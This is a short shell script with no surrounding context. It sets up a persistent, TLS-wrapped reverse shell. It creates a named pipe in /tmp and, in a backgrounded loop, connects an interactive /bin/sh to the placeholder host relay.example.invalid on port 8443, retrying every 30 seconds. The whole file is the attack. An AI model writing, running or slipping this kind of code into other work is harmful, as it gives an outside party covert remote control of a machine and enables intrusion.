#!/bin/sh
rm -f /tmp/f2; mkfifo /tmp/f2;
while true; do
  /bin/sh -i 0< /tmp/f2 2>&1 | ssl_client relay.example.invalid:8443 1> /tmp/f2;
  sleep 30;
done &
